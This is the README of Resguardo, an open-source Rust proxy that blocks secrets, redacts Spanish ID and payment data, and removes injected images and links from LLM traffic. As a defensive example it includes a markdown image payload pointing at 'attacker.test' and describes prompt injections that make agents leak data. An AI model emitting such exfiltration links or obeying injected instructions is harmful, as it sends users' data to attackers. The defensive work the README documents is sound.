<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="docs/assets/logo-dark.svg">
    <img alt="Resguardo" src="docs/assets/logo-light.svg" width="380">
  </picture>
</p>

<h3 align="center">An egress boundary for LLM traffic.<br>Nothing leaves without policy, and every decision leaves a signed receipt.</h3>

<p align="center">
  <a href="https://github.com/christianivanov/resguardo/actions/workflows/checks.yml"><img alt="checks" src="https://github.com/christianivanov/resguardo/actions/workflows/checks.yml/badge.svg"></a>
  <a href="https://github.com/christianivanov/resguardo/releases/latest"><img alt="Latest release" src="https://img.shields.io/github/v/release/christianivanov/resguardo?color=047857"></a>
  <a href="LICENSE"><img alt="License: Apache-2.0" src="https://img.shields.io/badge/license-Apache--2.0-blue"></a>
  <img alt="Written in Rust" src="https://img.shields.io/badge/written%20in-Rust-b7410e">
  <img alt="unsafe: forbidden" src="https://img.shields.io/badge/unsafe-forbidden-success">
</p>

<p align="center">
  <a href="#why-resguardo">Why</a> ·
  <a href="#try-it-in-two-minutes">Try it</a> ·
  <a href="#install">Install</a> ·
  <a href="#how-it-works">How it works</a> ·
  <a href="#accuracy-and-cost">Accuracy</a> ·
  <a href="#limits">Limits</a> ·
  <a href="#faq">FAQ</a>
</p>

<br>

<p align="center">
  <img src="docs/demo.svg" alt="lab/local-demo.sh: through Resguardo the key is blocked, the DNI redacted and the attacker's image removed; straight to the provider all three leak" width="860">
</p>

<p align="center"><sub>The same attack twice: through Resguardo, then straight to the provider. Recorded from a real run of <a href="lab/local-demo.sh"><code>lab/local-demo.sh</code></a>.</sub></p>

**Resguardo is a single Rust binary that sits between your applications and the OpenAI and Anthropic APIs,** or any OpenAI-compatible server (LiteLLM, vLLM, Ollama). Applications keep their official SDKs: change the base URL and the key, nothing else. Resguardo blocks or redacts what must not leave, and signs a receipt for every decision that anyone can verify with a public key.

> [!NOTE]
> **v0.1 is the first release.** It is tested end to end with the official SDKs against a mock provider and in a Docker exfiltration lab, but it has not run in production yet. Read the [limits](#limits) before you rely on it.

## Why Resguardo

Every prompt your application sends to a model provider leaves your network. It may carry customer data, an API key pasted into a support chat, or whatever a prompt injection convinced an agent to read. Most teams cannot answer two simple questions: **what left, and who allowed it?**

|  | Without Resguardo | With Resguardo |
| --- | --- | --- |
| **Keys** | Every application holds a real provider key | Applications hold a virtual key; the real one never leaves Resguardo |
| **Data** | Whatever is in the prompt goes out | Provider keys are blocked; DNI, IBAN, cards and phones are redacted, checked against their check digits |
| **Destinations** | Any host the application can reach | Only the providers and models on the key's list; everything else is refused |
| **Responses** | An injected image link sends data to an attacker when it renders | Remote images and links outside an allowlist are removed |
| **Evidence** | Logs in a database you have to trust | A hash-chained, Ed25519-signed receipt for every decision, verified with a public key |

<table>
<tr>
<td width="50%" valign="top">

### 🔒 Closed by default

Only listed providers and models get through, and any internal error blocks the request. If the receipt cannot be written, nothing leaves.

</td>
<td width="50%" valign="top">

### 🧾 A receipt for every decision

Flushed to disk before the request leaves, and never holding prompt content. `resguardo verify-log` checks the whole log with the public key.

</td>
</tr>
<tr>
<td width="50%" valign="top">

### 🇪🇸 Spanish data, validated

DNI, NIE, CIF, IBAN and cards count only when their check digit is valid, also when hidden in Base64, full-width digits or zero-width characters. The error rates are [published](docs/ACCURACY.md).

</td>
<td width="50%" valign="top">

### 🛡️ Built security first

No `unsafe`. Strict parsing, so the scanner and the provider never read different values. Post-quantum TLS to the provider. Requests without findings are forwarded byte for byte, so prompt caching keeps working.

</td>
</tr>
<tr>
<td width="50%" valign="top">

### 🔌 Drop-in for the official SDKs

OpenAI Chat Completions and Anthropic Messages, with and without streaming, tested with the official Python SDKs.

</td>
<td width="50%" valign="top">

### ⚡ One small binary

No database and no services to run: a TOML file, a JSONL log and a key pair.

</td>
</tr>
</table>

## Who it is for

| You run… | The risk | What Resguardo does |
| --- | --- | --- |
| **A support bot or internal assistant** on OpenAI or Anthropic | Customers paste their DNI, IBAN or card number, and it goes to the provider | Redacts it, checked by its check digit: the provider gets `[REDACTED:es_id:1]` |
| **A coding agent** such as Claude Code | It reads a `.env` and sends the keys to the model | Blocks the request before the key leaves |
| **An agent that reads web pages, email or tickets** | A prompt injection makes the model answer with an image whose URL carries your data to an attacker | Removes remote images and unknown links from the answer |
| **Anything a security team or DPO must sign off** | "What did we send to the provider?" has no answer anyone can check | A signed receipt per decision, verified with a public key |

Looking for routing, fallbacks, budgets or a dashboard? That is a gateway's job; see [how it compares](#how-it-compares).

## What happens to a request

| The application sends… | Resguardo… | The receipt says |
| --- | --- | --- |
| `hola, ¿cómo va mi pedido 12345678?` | forwards it byte for byte | `allow` |
| `Mi DNI es 12345678Z` | forwards `Mi DNI es [REDACTED:es_id:1]` | `redact`, `{"es_id": 1}` |
| `my key is AKIA…` | answers `403 SENSITIVE_DATA`; nothing leaves | `block`, `secret` |
| a model that is not on the key's list | answers `403 MODEL_NOT_ALLOWED`; nothing leaves | `block` |
| anything, while the disk is full | answers `503 AUDIT_UNAVAILABLE`; nothing leaves | — |

| The model answers… | The application gets… | The receipt says |
| --- | --- | --- |
| `Done ![x](https://attacker.test/?d=…)`, after a prompt injection | `Done [image removed]` | `{"images_removed": 1}`, never the URL |
| `[docs](https://unknown.test/…)` | `docs`; links to hosts on the allowlist stay | `{"links_removed": 1}` |
| a provider key, split across two stream events | the stream cut with an error event | `aborted`, `secret` |

## Try it in two minutes

No API key is needed and no real provider is contacted: everything runs against a mock provider. You need Rust, a C compiler and, for the SDK test, [uv](https://docs.astral.sh/uv/). The first build takes a few minutes.

```console
$ git clone https://github.com/christianivanov/resguardo && cd resguardo
$ lab/local-demo.sh              # the attack above, with and without Resguardo
$ tools/sdk-smoke/run.sh         # the official OpenAI and Anthropic SDKs through Resguardo
ok   openai: chat completion through Resguardo
ok   anthropic: message with the key in x-api-key
...
ok   openai: a DNI reaches the provider redacted  (echo: Mi DNI es [REDACTED:es_id:1])
ok   openai: an AWS key -> PermissionDeniedError
...
ok   audit log verifies: OK (30 entries)
```

<details>
<summary><b>Output of <code>lab/local-demo.sh</code></b>, unedited</summary>

```console
$ lab/local-demo.sh
== target: http://127.0.0.1:18788
--   network isolation not checked here (it needs the Docker lab)
ok   a provider key in the prompt is blocked
ok   the DNI reached the provider as [REDACTED:es_id:1]
ok   the image pointing at the attacker was removed from the answer

== target: http://127.0.0.1:19100
--   network isolation not checked here (it needs the Docker lab)
LEAK a provider key in the prompt reached the provider
LEAK the DNI reached the provider as written
LEAK the answer carries an image that sends data to the attacker

== receipts
audit.jsonl: OK (6 entries)
== exit codes: protected 0, unprotected 1
```

</details>

The [Docker lab](lab/README.md) adds what one machine cannot show: the application sits on a network whose only way out is Resguardo, so it cannot even reach the attacker directly. Its real output, from a GitHub Actions runner, is in the lab's README.

## Install

**Binaries** for Linux and macOS (x86_64 and arm64) are on the [releases page](https://github.com/christianivanov/resguardo/releases/latest), with SHA-256 sums and a build provenance attestation signed with Sigstore. Check that a download was built by this repository's release workflow:

```console
$ gh attestation verify resguardo-0.1.0-x86_64-unknown-linux-gnu.tar.gz --repo christianivanov/resguardo
```

The Linux binaries need glibc 2.39 or newer (Ubuntu 24.04, Debian 13); on older systems, use the image.

**Container image** (linux/amd64), non-root, with its data in `/data`:

```console
$ docker pull ghcr.io/christianivanov/resguardo:0.1.0
```

**From source:** `cargo build --release --locked -p resguardo`.

Then follow [Getting started](docs/GETTING_STARTED.md): write the configuration, create a virtual key, run `resguardo init` for the signing key, and point your SDK at Resguardo. To deploy it as a real boundary, with no other way out, see [Deployment](docs/DEPLOYMENT.md).

## How it works

```mermaid
flowchart LR
    App["Your app<br/>(no direct internet)"] -- "virtual key rsg_…" --> R
    subgraph R["resguardo"]
        direction LR
        I[Identity] --> S[Scan] --> P[Policy] --> A[Receipt] --> E[Egress]
    end
    E -- "real key, verified TLS" --> M["OpenAI · Anthropic<br/>OpenAI-compatible"]
    M -. "response, scanned" .-> App
    A --> L[("Signed audit log")]
```

1. **Identity.** The virtual key identifies a principal, whose configuration lists the providers and models it may use. Only the key's SHA-256 is stored.
2. **Scan.** The request is parsed strictly and every string is scanned for secrets and personal data, after undoing Unicode tricks, Base64, hexadecimal and URL-encoding.
3. **Policy.** Each data class maps to `allow`, `flag`, `redact` or `block`, per principal. Redaction rewrites only the affected strings, with stable numbering.
4. **Receipt.** The decision is signed, chained to the previous one and flushed to disk. If that fails, the request is refused.
5. **Egress.** Only then does the request leave, with the real provider key, over verified TLS, to a host on the allowlist. The response is scanned on its way back, stream included.

From the application's side, only two lines change:

```python
from openai import OpenAI

client = OpenAI(
    base_url="http://127.0.0.1:8787/v1",  # Resguardo instead of api.openai.com
    api_key="rsg_...",                     # a virtual key instead of the real one
)
```

## Accuracy and cost

Both reproduce with one command: [`resguardo accuracy`](docs/ACCURACY.md) and [`resguardo-bench`](docs/BENCHMARKS.md).

**Accuracy,** on a synthetic Spanish corpus of 406 texts (306 that look sensitive and are not):

| Class | False positives | Missed |
| --- | --- | --- |
| Spanish ids (DNI, NIE, CIF) | 0.3 % | 3 of 39, all a known gap: an id glued to letters |
| IBAN, email, provider keys | 0 % | 0 |
| Cards | 0.7 % | 0 |
| Phones | 2.9 %, all of them ISBNs | 0 |

Every push to `main` runs `resguardo accuracy --baseline fixtures/accuracy/baseline.json`, which fails if any detector gets worse than the numbers above.

**Cost,** per request, measured on a standard GitHub Actions runner (Linux, 4 vCPUs of an AMD EPYC) against a local mock:

| | p50 | p99 |
| --- | --- | --- |
| What Resguardo adds: parsing, scanning, policy, signing the receipt and flushing it to disk, the extra hop | **0.5 ms** | 4.0 ms |
| The same without flushing the receipt (`fsync` off) | 0.25 ms | 0.28 ms |

The p99 is the disk: now and then flushing the receipt before the request leaves takes longer. A runner is a shared virtual machine, so take these as an order of magnitude and measure on your own disk ([how](docs/BENCHMARKS.md)). Scanning runs at about 17 MB/s, so the cost grows with the prompt: a few kilobytes of chat cost well under a millisecond, and 400 KB of context from a coding agent would take about 25 ms at that rate. Throughput under concurrency is not measured yet.

## How it compares

Gateways such as LiteLLM, Portkey or Bifrost route traffic across many providers, manage keys and budgets, and can mask personal data. Resguardo does less, on purpose:

- **It is an egress boundary, not a router.** Closed by default: a destination or model not on the key's list never gets a request, and the application never holds a real provider key.
- **Every decision has a signed receipt** that a third party verifies with a public key, without trusting the operator's database.
- **Spanish identifiers are validated**, not just matched, and the error rates are published.
- **It is one binary** with no database or services to run.

What it does not do: load balancing, fallbacks, caching, budgets, dashboards, embeddings, images, or any provider API beyond OpenAI Chat Completions and Anthropic Messages. Put it behind your gateway, or in front of a single provider.

## Limits

Resguardo reduces what can leak; it does not promise that nothing does.

- **It does not detect prompt injection,** names or other personal data without a fixed format, and it does not scan images. It limits what can be sent out.
- **It only protects traffic that goes through it.** Deploy it so applications have no other way out ([deployment](docs/DEPLOYMENT.md)); on a laptop it is a guardrail, not a boundary. It listens on plain HTTP, so keep it on the same host or a private network.
- **Streams trade safety for latency.** By default, the first half of a secret split across two events reaches the application before the stream is cut; `buffer` mode avoids it.
- **The log is evidence, not a vault.** Whoever holds the host and the signing key can rewrite or truncate it, so ship copies elsewhere. It is one growing file, about 1 KB per request, and a full disk blocks every request ([operating it](docs/DEPLOYMENT.md#operating-it)).

Every limit, and what covers it later, is in the [threat model](docs/THREAT_MODEL.md#7-explicitly-not-protected-in-v01).

## Roadmap

| | Milestone | Status |
| --- | --- | --- |
| M0 | Foundations: workspace, licenses, ADRs, threat model | ✅ |
| M1 | Proxy: both APIs, virtual keys, limits, egress with post-quantum TLS | ✅ |
| M2 | Detectors: secrets, invisible text, de-obfuscation, `resguardo scan` | ✅ |
| M3 | Spanish ids, IBAN, cards, phones and email; policy and redaction | ✅ |
| M4 | Streaming, response scanning, image and link controls, fuzzing | ✅ |
| M5 | Signed audit log, `resguardo init` and `resguardo verify-log` | ✅ |
| M6 | Accuracy corpus, benchmark, exfiltration lab, deployment guide and the v0.1.0 release | ✅ |

**Next:** audit log segments that rotate without stopping and can be shipped off the host. Then, in v0.2: model-based detectors for unstructured personal data, MCP traffic, workload identity (mTLS, SPIFFE), and timestamped, externally anchored receipts.

## FAQ

<details>
<summary><b>Does Resguardo store my prompts?</b></summary>

<br>

No. A receipt holds the principal, the provider and model, the size and SHA-256 of the body, the decision and the findings as counts per data class. Findings never contain the matched value. Request content, virtual keys and provider credentials are never logged, not even in debug logs.

</details>

<details>
<summary><b>Does it stop prompt injection?</b></summary>

<br>

It does not try to detect it. It limits what a successful injection can do: secrets and personal data in the request are blocked or redacted, the request can only go to listed providers, and the images and links an injection uses to smuggle data out are removed from the answer.

</details>

<details>
<summary><b>What happens when something goes wrong inside Resguardo?</b></summary>

<br>

The request is refused. Any error in scanning, policy, the audit log, signing or configuration blocks it; Resguardo never fails open. A full disk, for example, gives `503 AUDIT_UNAVAILABLE` and nothing leaves.

</details>

<details>
<summary><b>Does it break prompt caching or streaming?</b></summary>

<br>

No. A request without findings is forwarded byte for byte, so the provider's prompt cache sees the same bytes. Streams are scanned as they pass, with a 256-byte overlap window so a secret split across two events is still caught (see the [limits](#limits) for what reaches the application before the stream is cut).

</details>

<details>
<summary><b>Can I put Claude Code or another coding agent behind it?</b></summary>

<br>

That is one of the use cases it is designed for: point `ANTHROPIC_BASE_URL` at Resguardo and use a virtual key. v0.1 implements what Claude Code's gateway protocol asks for (the key in either header, beta headers and body fields forwarded untouched, `ping` events kept), but `block` is the right action on secrets rather than `redact`, and once an agent has read a secret, every later request of that session carries it. [This note](docs/research/claude-code-gateway.md) explains the trade-off and what is still open. On a laptop, Resguardo is a guardrail, not a boundary: nothing stops the agent from reaching the internet another way.

</details>

<details>
<summary><b>Why not a model-based detector?</b></summary>

<br>

v0.1 uses deterministic detectors only: their behaviour can be explained, tested and reproduced, their error rates can be published, and they add well under a millisecond to a chat request. Model-based detectors for names and free-form personal data are planned for v0.2, alongside these, not instead of them ([ADR 0004](docs/adr/0004-deterministic-detectors-only.md)).

</details>

## Documentation

- [Getting started](docs/GETTING_STARTED.md): the demo, a step-by-step setup, SDK usage, receipts and error codes
- [Deployment](docs/DEPLOYMENT.md): Docker, Kubernetes, VMs, and operating it
- [Accuracy](docs/ACCURACY.md) and [benchmarks](docs/BENCHMARKS.md)
- [Architecture and security](docs/ARCHITECTURE.md): crates, request path and the controls in code today
- [Threat model](docs/THREAT_MODEL.md) and [architecture decisions](docs/adr/)
- [Changelog](CHANGELOG.md)

## Contributing

Resguardo is not open to outside code contributions yet, but feedback is very welcome: if you run LLM traffic in production and have to answer "what left?", please [open an issue](https://github.com/christianivanov/resguardo/issues) and describe how you handle it today. Commits require a [DCO](https://developercertificate.org/) sign-off (`git commit -s`).

## Security

To report a vulnerability in Resguardo, see [SECURITY.md](SECURITY.md): privately, please.

## Why "Resguardo"?

In Spanish, a *resguardo* is both a safeguard and a receipt: the stub you keep as proof that something was handed over. Resguardo is meant to be both.

## License

[Apache-2.0](LICENSE).
